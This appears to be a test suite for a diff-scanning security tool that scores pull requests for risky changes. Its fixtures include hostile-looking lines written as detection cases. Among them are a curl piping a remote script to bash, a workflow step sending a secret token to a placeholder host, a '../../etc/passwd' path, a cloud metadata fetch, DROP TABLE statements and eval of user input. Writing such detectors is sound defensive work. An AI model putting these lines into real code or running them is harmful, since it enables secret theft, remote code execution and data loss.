import assert from "node:assert/strict";
import { test } from "node:test";
import {
  HEURISTICS_VERSION,
  analyzeDiff,
  highestTier,
  parseUnifiedPatchHunks,
} from "../dist/heuristics.js";

const PINNED_SHA = "b4ffde65f46336ab88eb53be808477a3936bae11";
const SIGNAL_ALLOWED_KEYS = new Set([
  "id",
  "category",
  "severity",
  "weight",
  "title",
  "action",
  "paths",
  "matchCount",
  "lineNumbers",
]);

function makePatch(newStart, addedLines, extra = {}) {
  const removedLines = extra.removedLines ?? [];
  const contextBefore = extra.contextBefore ?? [];
  const contextAfter = extra.contextAfter ?? [];
  const oldStart = extra.oldStart ?? newStart;
  const oldLines = contextBefore.length + removedLines.length + contextAfter.length;
  const newLines = contextBefore.length + addedLines.length + contextAfter.length;
  const body = [
    ...contextBefore.map(l => ` ${l}`),
    ...removedLines.map(l => `-${l}`),
    ...addedLines.map(l => `+${l}`),
    ...contextAfter.map(l => ` ${l}`),
  ];
  return `@@ -${oldStart},${oldLines} +${newStart},${newLines} @@\n${body.join("\n")}`;
}

function signalIds(analysis) {
  return analysis.signals.map(s => s.id);
}

function assertNoSignalLeaks(analysis, forbiddenSubstrings) {
  for (const signal of analysis.signals) {
    for (const key of Object.keys(signal)) {
      assert.equal(SIGNAL_ALLOWED_KEYS.has(key), true, `unexpected signal key: ${key}`);
    }
    const serialized = JSON.stringify(signal);
    for (const forbidden of forbiddenSubstrings) {
      assert.equal(
        serialized.includes(forbidden),
        false,
        `signal ${signal.id} leaked forbidden substring`,
      );
    }
  }
}

test("exports HEURISTICS_VERSION and highestTier helper", () => {
  assert.equal(HEURISTICS_VERSION, "4");
  assert.equal(highestTier("none", "low"), "low");
  assert.equal(highestTier("high", "medium"), "high");
  assert.equal(highestTier("critical", "high"), "critical");
  assert.equal(highestTier("low", "low"), "low");
  assert.equal(highestTier("none", "none"), "none");
});

test("parseUnifiedPatchHunks extracts accurate hunk ranges and content", () => {
  const patch = [
    "diff --git a/src/a.ts b/src/a.ts",
    "--- a/src/a.ts",
    "+++ b/src/a.ts",
    "@@ -1,2 +1,3 @@ export function foo() {",
    " const a = 1;",
    "+const b = 2;",
    " return a;",
    "@@ -10 +11 @@",
    "-const oldVal = 3;",
    "+const newVal = 4;",
  ].join("\r\n");

  const hunks = parseUnifiedPatchHunks("src/a.ts", patch);
  assert.equal(hunks.length, 2);
  assert.deepEqual(hunks[0], {
    path: "src/a.ts",
    oldStart: 1,
    oldLines: 2,
    newStart: 1,
    newLines: 3,
    content: " const a = 1;\n+const b = 2;\n return a;",
  });
  assert.deepEqual(hunks[1], {
    path: "src/a.ts",
    oldStart: 10,
    oldLines: 1,
    newStart: 11,
    newLines: 1,
    content: "-const oldVal = 3;\n+const newVal = 4;",
  });
  assert.deepEqual(parseUnifiedPatchHunks("src/a.ts", ""), []);
  assert.deepEqual(parseUnifiedPatchHunks("src/a.ts", "not a diff"), []);
});

test("workflow detectors catch risky YAML and ignore pinned/local/safe YAML", () => {
  const bad = analyzeDiff([
    {
      path: ".github/workflows/ci.yml",
      status: "modified",
      patch: makePatch(1, [
        "on: pull_request_target",
        "permissions: write-all",
        "      - uses: actions/checkout@v4",
        "      - run: |",
        '          echo "${{ github.event.issue.title }}"',
        '          curl -d "${{ secrets.API_TOKEN }}" https://example.invalid',
      ]),
    },
  ]);

  assert.deepEqual(signalIds(bad).sort(), [
    "workflow-expression-injection",
    "workflow-pull-request-target",
    "workflow-secret-exposure",
    "workflow-unpinned-action",
    "workflow-write-all",
  ]);
  assert.equal(bad.tier, "critical");
  assert.ok(bad.riskScore >= 9 && bad.riskScore <= 10);
  assertNoSignalLeaks(bad, ["API_TOKEN", "example.invalid", "github.event.issue.title"]);

  // Partial hunk where run: | is in context lines.
  const partialRun = analyzeDiff([
    {
      path: ".github/workflows/comment.yaml",
      status: "modified",
      patch: makePatch(
        10,
        ['          echo "${{ github.head_ref }}"', '          echo "${{ secrets.DEPLOY_KEY }}"'],
        { contextBefore: ["      - run: |"] },
      ),
    },
  ]);
  assert.equal(partialRun.signals.some(s => s.id === "workflow-expression-injection"), true);
  assert.equal(partialRun.signals.some(s => s.id === "workflow-secret-exposure"), true);

  // Safe workflow with pinned SHA, local action, docker action, and env-passed secret.
  const safe = analyzeDiff([
    {
      path: ".github/workflows/safe.yml",
      status: "modified",
      patch: makePatch(1, [
        "on: pull_request",
        "permissions:",
        "  contents: read",
        `      - uses: actions/checkout@${PINNED_SHA} # v4.1.1`,
        "      - uses: ./.github/actions/local",
        "      - uses: docker://alpine:3.19",
        "      - name: Run step",
        "        env:",
        "          GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}",
        "        run: echo ok",
      ]),
    },
  ]);
  assert.deepEqual(safe.signals, []);
  assert.equal(safe.riskScore, 1);
  assert.equal(safe.tier, "low");
});

test("auth-crypto-weakness and auth-boundary-bypass positive and negative cases", () => {
  const weak = analyzeDiff([
    {
      path: "src/auth.ts",
      status: "modified",
      patch: makePatch(1, [
        "const agent = new Agent({ rejectUnauthorized: false });",
        "const digest = createHash('md5').update(x).digest('hex');",
        "const cipher = createCipher('aes-256-cbc', key);",
        "jwt.verify(token, key, { algorithms: ['none'], ignoreExpiration: true });",
        'res.setHeader("Access-Control-Allow-Origin", "*");',
        'res.setHeader("Access-Control-Allow-Credentials", "true");',
        "const skipAuth = true;",
        "fs.chmodSync(file, 0o777);",
      ]),
    },
  ]);
  assert.equal(weak.signals.some(s => s.id === "auth-crypto-weakness"), true);
  assert.equal(weak.signals.some(s => s.id === "auth-boundary-bypass"), true);
  assert.ok(weak.riskScore >= 7 && weak.riskScore <= 10);
  assert.ok(weak.tier === "high" || weak.tier === "critical");

  const pythonAndGo = analyzeDiff([
    {
      path: "src/client.py",
      status: "modified",
      patch: makePatch(1, ["requests.get(url, verify=False)"]),
    },
    {
      path: "src/client.go",
      status: "modified",
      patch: makePatch(1, ["tlsCfg := &tls.Config{InsecureSkipVerify: true}"]),
    },
    {
      path: "src/env.sh",
      status: "modified",
      patch: makePatch(1, ["export NODE_TLS_REJECT_UNAUTHORIZED=0", "chmod 777 /tmp/app"]),
    },
  ]);
  assert.equal(pythonAndGo.signals.some(s => s.id === "auth-crypto-weakness"), true);
  assert.equal(pythonAndGo.signals.some(s => s.id === "auth-boundary-bypass"), true);

  // Harmless lookalikes: sha256, createCipheriv, wildcard CORS without credentials, requireAuth: true.
  const safe = analyzeDiff([
    {
      path: "src/auth.ts",
      status: "modified",
      patch: makePatch(1, [
        "const agent = new Agent({ rejectUnauthorized: true });",
        "const digest = createHash('sha256').update(x).digest('hex');",
        "const cipher = createCipheriv('aes-256-gcm', key, iv);",
        "jwt.verify(token, key, { algorithms: ['RS256'] });",
        'res.setHeader("Access-Control-Allow-Origin", "*");',
        "const opts = { requireAuth: true };",
        "fs.chmodSync(file, 0o600);",
      ]),
    },
  ]);
  assert.deepEqual(safe.signals, []);
});

test("command-injection and sql-injection catch sinks and ignore harmless lookalikes", () => {
  const cmdBad = analyzeDiff([
    {
      path: "src/runner.ts",
      status: "modified",
      patch: makePatch(1, [
        "execSync(`ls ${dir}`);",
        "child_process.exec(cmd);",
        "exec(userCmd);",
        "spawn('ls', [], { shell: true });",
        "const fn = new Function('return ' + expr);",
        "vm.runInNewContext(code);",
        "eval(input);",
      ]),
    },
    {
      path: "src/run.py",
      status: "modified",
      patch: makePatch(1, ["subprocess.run(cmd, shell=True)", "os.system(cmd)"]),
    },
  ]);
  const cmdSig = cmdBad.signals.find(s => s.id === "command-injection");
  assert.ok(cmdSig);
  assert.equal(cmdSig.severity, "critical");
  assert.equal(cmdSig.matchCount, 9);
  assert.ok(cmdBad.riskScore >= 9 && cmdBad.riskScore <= 10);
  assert.equal(cmdBad.tier, "critical");

  const cmdSafe = analyzeDiff([
    {
      path: "src/parser.ts",
      status: "modified",
      patch: makePatch(1, [
        "const m = regex.exec(line);",
        "const n = re.exec(text);",
        "const p = pattern.exec(buf);",
        "db.exec('SELECT 1');",
        "sql.exec('SELECT 1');",
        "stmt.exec();",
        "model.eval();",
        "function exec(arg) { return arg; }",
      ]),
    },
  ]);
  assert.equal(cmdSafe.signals.some(s => s.id === "command-injection"), false);

  const sqlBad = analyzeDiff([
    {
      path: "src/db/users.ts",
      status: "modified",
      patch: makePatch(1, [
        "db.query(`SELECT * FROM users WHERE id = ${userId}`);",
        'db.execute("DELETE FROM sessions WHERE id = " + sessionId);',
        'db.raw("SELECT " + col);',
      ]),
    },
    {
      path: "src/db/users.py",
      status: "modified",
      patch: makePatch(1, ['cursor.execute(f"SELECT * FROM users WHERE name = {name}")']),
    },
  ]);
  const sqlSig = sqlBad.signals.find(s => s.id === "sql-injection");
  assert.ok(sqlSig);
  assert.equal(sqlSig.severity, "critical");
  assert.equal(sqlSig.matchCount, 4);
  assert.ok(sqlBad.riskScore >= 9 && sqlBad.riskScore <= 10);
  assert.equal(sqlBad.tier, "critical");
  assertNoSignalLeaks(sqlBad, ["userId", "sessionId", "SELECT * FROM"]);

  // Parameterized SQL must NOT trigger.
  const sqlSafe = analyzeDiff([
    {
      path: "src/db/users.ts",
      status: "modified",
      patch: makePatch(1, [
        "db.query(`SELECT * FROM users WHERE id = $1`, [userId]);",
        'db.query("SELECT * FROM users WHERE id = ?", [userId]);',
        'db.query("UPDATE users SET active = 1 WHERE id = $1", [offset + 1]);',
      ]),
    },
  ]);
  assert.equal(sqlSafe.signals.some(s => s.id === "sql-injection"), false);
});

test("destructive-db-ddl, ssrf-path-traversal, supply-chain-hook, and docs-security-guarantee", () => {
  const ddlBad = analyzeDiff([
    {
      path: "migrations/001.sql",
      status: "added",
      patch: makePatch(1, [
        "DROP TABLE users;",
        "TRUNCATE TABLE audit_log;",
        "ALTER TABLE accounts DROP COLUMN legacy_id;",
        "DELETE FROM temp_rows;",
      ]),
    },
  ]);
  const ddlSig = ddlBad.signals.find(s => s.id === "destructive-db-ddl");
  assert.ok(ddlSig);
  assert.equal(ddlSig.matchCount, 4);

  const ddlSafe = analyzeDiff([
    {
      path: "migrations/002.sql",
      status: "added",
      patch: makePatch(1, [
        "-- DROP TABLE old_users;",
        "DELETE FROM temp_rows WHERE created_at < NOW();",
      ]),
    },
  ]);
  assert.equal(ddlSafe.signals.some(s => s.id === "destructive-db-ddl"), false);

  const egressBad = analyzeDiff([
    {
      path: "src/files.ts",
      status: "modified",
      patch: makePatch(1, [
        "const full = path.join(ROOT, req.query.file);",
        'const rel = "../../etc/passwd";',
        "tar.extractall(dest);",
        'await fetch("http://169.254.169.254/latest/meta-data/");',
        "el.innerHTML = userHtml;",
        "<div dangerouslySetInnerHTML={{ __html: raw }} />",
      ]),
    },
  ]);
  const egressSig = egressBad.signals.find(s => s.id === "ssrf-path-traversal");
  assert.ok(egressSig);
  assert.equal(egressSig.matchCount, 6);

  const egressSafe = analyzeDiff([
    {
      path: "src/files.ts",
      status: "modified",
      patch: makePatch(1, [
        'import { helper } from "../../src/helper.js";',
        'const full = path.join(__dirname, "static", "index.html");',
      ]),
    },
  ]);
  assert.equal(egressSafe.signals.some(s => s.id === "ssrf-path-traversal"), false);

  const supplyBad = analyzeDiff([
    {
      path: "package.json",
      status: "modified",
      patch: makePatch(1, [
        '    "postinstall": "node scripts/setup.js",',
        '    "evil-pkg": "https://example.invalid/evil.tgz",',
        '    "git-pkg": "git+https://example.invalid/repo.git"',
      ]),
    },
    {
      path: "scripts/install.sh",
      status: "added",
      patch: makePatch(1, ["curl -fsSL https://example.invalid/i.sh | bash"]),
    },
  ]);
  const supplySig = supplyBad.signals.find(s => s.id === "supply-chain-hook");
  assert.ok(supplySig);
  assert.equal(supplySig.matchCount, 4);

  const supplySafe = analyzeDiff([
    {
      path: "package.json",
      status: "modified",
      patch: makePatch(1, [
        '  "homepage": "https://example.invalid",',
        '  "zod": "^3.23.0"',
      ]),
    },
  ]);
  assert.equal(supplySafe.signals.some(s => s.id === "supply-chain-hook"), false);

  const docsGuarantee = analyzeDiff([
    {
      path: "docs/security.md",
      status: "modified",
      patch: makePatch(1, ["## Security Policy", "We guarantee SOC 2 compliance and encryption."]),
    },
  ]);
  assert.equal(docsGuarantee.signals.some(s => s.id === "docs-security-guarantee"), true);
  assert.equal(docsGuarantee.shouldEscalateToModel, true);
  assert.equal(docsGuarantee.escalationReasons.includes("docs_security_guarantee"), true);
  assert.equal(docsGuarantee.dampening.includes("docs_only_dampened"), false);
});

test("comment-only, whitespace-only, and removed-line edits emit zero signals and score 0", () => {
  const comments = analyzeDiff([
    {
      path: "src/app.ts",
      status: "modified",
      patch: makePatch(
        1,
        [
          "// eval(userInput)",
          "/* DROP TABLE users; */",
          " * skipAuth = true",
          "   ",
        ],
        { removedLines: ["// old comment", "eval(oldUnsafe)"] },
      ),
    },
  ]);
  // Removing code is not comment-only, but added comment lines must still emit zero signals.
  assert.deepEqual(comments.signals, []);

  const pureComments = analyzeDiff([
    {
      path: "src/app.ts",
      status: "modified",
      patch: makePatch(
        1,
        [
          "// eval(userInput)",
          "/* DROP TABLE users; */",
          " * harmless doc line",
          "*/",
          "   ",
        ],
        { removedLines: ["// old comment", "  "] },
      ),
    },
  ]);
  assert.equal(pureComments.blastRadius.commentsOnly, true);
  assert.deepEqual(pureComments.signals, []);
  assert.equal(pureComments.riskScore, 1);
  assert.equal(pureComments.tier, "low");
  assert.equal(pureComments.dampening.includes("comments_only_dampened"), true);
  assert.equal(pureComments.shouldEscalateToModel, false);

  const yamlComments = analyzeDiff([
    {
      path: ".github/workflows/ci.yml",
      status: "modified",
      patch: makePatch(1, ["# on: pull_request_target", ""]),
    },
  ]);
  assert.equal(yamlComments.blastRadius.commentsOnly, true);
  assert.equal(yamlComments.riskScore, 1);
  assert.equal(yamlComments.shouldEscalateToModel, false);
});

test("noise dampening for 2000-line doc-only and 2000-line test-only PRs vs 10-line critical PR", () => {
  const bigDocs = analyzeDiff([
    {
      path: "docs/handbook.md",
      status: "modified",
      additions: 2000,
      deletions: 100,
      patch: makePatch(1, ["This paragraph explains how the CLI works."]),
    },
  ]);
  assert.equal(bigDocs.blastRadius.docsOnly, true);
  assert.equal(bigDocs.blastRadius.churn, 0);
  assert.equal(bigDocs.riskScore, 1);
  assert.equal(bigDocs.tier, "low");
  assert.equal(bigDocs.dampening.includes("docs_only_dampened"), true);
  assert.equal(bigDocs.shouldEscalateToModel, false);

  const bigTests = analyzeDiff([
    {
      path: "test/suite.test.mjs",
      status: "modified",
      additions: 2000,
      deletions: 0,
      patch: makePatch(1, ["assert.equal(1 + 1, 2);", "const skipAuth = true;"]),
    },
  ]);
  assert.equal(bigTests.blastRadius.testsOnly, true);
  assert.equal(bigTests.blastRadius.testDelta, "test-only");
  assert.equal(bigTests.dampening.includes("tests_only_dampened"), true);
  assert.ok(bigTests.riskScore <= 3, `expected <= 3, got ${bigTests.riskScore}`);
  assert.equal(bigTests.tier, "low");

  const smallCritical = analyzeDiff([
    {
      path: ".github/workflows/release.yml",
      status: "modified",
      additions: 10,
      deletions: 0,
      patch: makePatch(1, ["on: pull_request_target"]),
    },
  ]);
  assert.ok(smallCritical.riskScore >= 9);
  assert.equal(smallCritical.tier, "critical");

  const smallSql = analyzeDiff([
    {
      path: "src/db.ts",
      status: "modified",
      additions: 10,
      deletions: 0,
      patch: makePatch(1, ["db.query(`SELECT * FROM users WHERE id = ${id}`);"]),
    },
  ]);
  assert.ok(smallSql.riskScore >= 9);
  assert.equal(smallSql.tier, "critical");
});

test("blast radius excludes docs, lockfiles, and generated files from code churn", () => {
  const analysis = analyzeDiff([
    { path: "src/api/users.ts", status: "modified", additions: 12, deletions: 4 },
    { path: "src/db/users.ts", status: "modified", additions: 8, deletions: 2 },
    { path: "docs/api.md", status: "modified", additions: 500, deletions: 50 },
    { path: "package-lock.json", status: "modified", additions: 1200, deletions: 800 },
    { path: "dist/bundle.min.js", status: "modified", additions: 900, deletions: 100 },
    { path: "snapshots/foo.snap", status: "modified", additions: 300, deletions: 0 },
  ]);

  assert.equal(analysis.blastRadius.codeAdditions, 20);
  assert.equal(analysis.blastRadius.codeDeletions, 6);
  assert.equal(analysis.blastRadius.churn, 26);
  assert.equal(analysis.blastRadius.testDelta, "missing");
  assert.equal(analysis.shouldEscalateToModel, true);
  assert.equal(analysis.escalationReasons.includes("cross_layer_missing_tests"), true);
});

test("analyzeDiff is byte-identical across permuted change orders", () => {
  const items = [
    {
      path: "src/z.ts",
      status: "modified",
      additions: 30,
      deletions: 5,
      patch: makePatch(1, ["const x = path.join(base, req.query.name);"]),
    },
    {
      path: ".github/workflows/ci.yml",
      status: "modified",
      additions: 10,
      deletions: 1,
      patch: makePatch(1, ["      - uses: actions/checkout@v4"]),
    },
    {
      path: "docs/notes.md",
      status: "modified",
      additions: 5,
      deletions: 0,
      patch: makePatch(1, ["We describe encryption details."]),
    },
    {
      path: "src/a.ts",
      previousPath: "src/old_a.ts",
      status: "renamed",
      additions: 15,
      deletions: 2,
      patch: makePatch(1, ["const ok = true;"]),
    },
  ];

  const baseline = JSON.stringify(analyzeDiff(items));
  const reversed = JSON.stringify(analyzeDiff([...items].reverse()));
  const shuffled = JSON.stringify(analyzeDiff([items[2], items[0], items[3], items[1]]));

  assert.equal(reversed, baseline);
  assert.equal(shuffled, baseline);
});

test("escalation gating handles mid-band risk, unruled code, and clean PRs", () => {
  const midBand = analyzeDiff([
    {
      path: ".github/workflows/ci.yml",
      status: "modified",
      additions: 60,
      deletions: 10,
      patch: makePatch(1, ["      - uses: actions/checkout@v4"]),
    },
  ]);
  assert.ok(midBand.riskScore >= 4 && midBand.riskScore <= 6);
  assert.equal(midBand.shouldEscalateToModel, true);
  assert.equal(midBand.escalationReasons.includes("ambiguous_risk_band"), true);

  const ruledMidBand = analyzeDiff(
    [
      {
        path: ".github/workflows/ci.yml",
        status: "modified",
        additions: 60,
        deletions: 10,
        patch: makePatch(1, ["      - uses: actions/checkout@v4"]),
      },
    ],
    {
      ruleFindings: [
        {
          id: "release",
          question: "CI changed",
          paths: [".github/workflows/ci.yml"],
          sensitivity: "high",
        },
      ],
    },
  );
  assert.equal(ruledMidBand.escalationReasons.includes("unruled_code_risk"), false);
  assert.equal(ruledMidBand.escalationReasons.includes("ambiguous_risk_band"), true);

  const clean = analyzeDiff([
    {
      path: "src/math.ts",
      status: "modified",
      additions: 5,
      deletions: 2,
      patch: makePatch(1, ["export const add = (a, b) => a + b;"]),
    },
  ]);
  assert.equal(clean.riskScore, 1);
  assert.equal(clean.tier, "low");
  assert.equal(clean.shouldEscalateToModel, false);
});

test("signals never leak secrets or raw patch snippets", () => {
  const secretToken = "ghp_SyntheticSecretTokenValueForTest123456";
  const analysis = analyzeDiff([
    {
      path: ".github/workflows/leak.yml",
      status: "modified",
      patch: makePatch(1, [
        `      - run: echo "${secretToken}"`,
        `      - run: curl -H "Auth: ${secretToken}" "\${{ secrets.REAL_TOKEN }}"`,
      ]),
    },
  ]);
  assert.equal(analysis.signals.length > 0, true);
  assertNoSignalLeaks(analysis, [secretToken, "curl -H", "REAL_TOKEN"]);
});

test("live audit regressions: test-file ../.. ignored, CI-only testDelta is n/a, maintainer copy used", () => {
  const goTest = analyzeDiff([
    {
      path: "internal/worldview/native_siblings_test.go",
      status: "added",
      patch: '@@ -0,0 +1,3 @@\n+cases := []struct{ in string }{\n+  {"../../outside"},\n+}\n',
    },
  ]);
  assert.equal(goTest.signals.some(s => s.id === "ssrf-path-traversal"), false);

  const mjsTest = analyzeDiff([
    {
      path: "scripts/demo-gate/artifact.test.mjs",
      status: "added",
      patch: "@@ -0,0 +1,2 @@\n+const ROOT = fileURLToPath(new URL('../../', import.meta.url));\n",
    },
  ]);
  assert.equal(mjsTest.signals.some(s => s.id === "ssrf-path-traversal"), false);

  const ciOnly = analyzeDiff([
    {
      path: ".github/workflows/ci.yml",
      status: "modified",
      patch: "@@ -1,2 +1,3 @@\n name: CI\n+timeout-minutes: 10\n",
    },
    {
      path: "package-lock.json",
      status: "modified",
      additions: 120,
      deletions: 110,
    },
  ]);
  assert.equal(ciOnly.blastRadius.testDelta, "n/a");

  const docRes = analyzeDiff([
    {
      path: "docs/security.md",
      status: "modified",
      patch: "@@ -1,2 +1,2 @@\n-old\n+Updated security policy statement.\n",
    },
  ]);
  const docSignal = docRes.signals.find(s => s.id === "docs-security-guarantee");
  assert.ok(docSignal);
  assert.match(docSignal.action, /maintainer/);
  assert.doesNotMatch(docSignal.action, /\bowner\b/i);

  // Pass-2 regression: Dependabot PRs touching workflows, lockfiles, and manifests must report n/a testDelta and zero bun.lock churn.
  const dependabot = analyzeDiff([
    { path: ".github/workflows/ci.yml", status: "modified", additions: 2, deletions: 2 },
    { path: "web/carbon-panel/bun.lock", status: "modified", additions: 80, deletions: 82 },
    { path: "web/carbon-panel/package.json", status: "modified", additions: 2, deletions: 2 },
    { path: "go.mod", status: "modified", additions: 29, deletions: 29 },
    { path: "go.sum", status: "modified", additions: 74, deletions: 75 },
  ]);
  assert.equal(dependabot.blastRadius.testDelta, "n/a");
  assert.equal(dependabot.blastRadius.codeAdditions, 33);
  assert.equal(dependabot.blastRadius.codeDeletions, 33);
});

test("pass-3 regressions: guarded path.join (PR #1097), no HIGH skew on trivial CI edits, and Dockerfile testDelta", () => {
  // PR #1097 hardened python3 unzip shim enforces os.path.commonpath right after os.path.join.
  const guardedUnzip = analyzeDiff(
    [
      {
        path: ".github/workflows/playwright-container-proof.yml",
        status: "modified",
        additions: 56,
        deletions: 1,
        patch: makePatch(120, [
          "          dest_abs = os.path.abspath(dest)",
          "          with zipfile.ZipFile(archive) as zf:",
          "              for info in zf.infolist():",
          "                  target = os.path.abspath(os.path.join(dest_abs, info.filename))",
          "                  if os.path.commonpath([dest_abs, target]) != dest_abs:",
          '                      raise ValueError(f"unsafe zip member: {info.filename}")',
          "                  with zf.open(info) as src, open(target, 'wb') as dst:",
          "                      dst.write(src.read())",
        ]),
      },
    ],
    {
      ruleFindings: [
        { id: "ci-release", sensitivity: "high", question: "CI changed", paths: [".github/workflows/playwright-container-proof.yml"] },
      ],
    },
  );
  assert.equal(guardedUnzip.signals.some(s => s.id === "ssrf-path-traversal"), false);
  assert.ok(guardedUnzip.riskScore >= 3 && guardedUnzip.riskScore <= 4, `expected 3-4/10, got ${guardedUnzip.riskScore}`);

  // Trivial 1-line CI fix matching a high path rule stays calibrated at 3/10 LOW (not HIGH).
  const trivialCi = analyzeDiff(
    [
      {
        path: ".github/workflows/mcp-dist.yml",
        status: "modified",
        additions: 2,
        deletions: 2,
        patch: makePatch(40, ['          if [[ "$SHA" =~ ^[0-9a-f]{40}$ ]]; then']),
      },
    ],
    {
      ruleFindings: [
        { id: "ci-release", sensitivity: "high", question: "CI changed", paths: [".github/workflows/mcp-dist.yml"] },
      ],
    },
  );
  assert.equal(trivialCi.riskScore, 3);
  assert.equal(trivialCi.tier, "low");

  // Docker/config-only PR should not report missing tests.
  const dockerOnly = analyzeDiff([
    { path: "Dockerfile", status: "modified", additions: 8, deletions: 4 },
    { path: "docker-compose.yml", status: "modified", additions: 5, deletions: 2 },
  ]);
  assert.equal(dockerOnly.blastRadius.testDelta, "n/a");
});
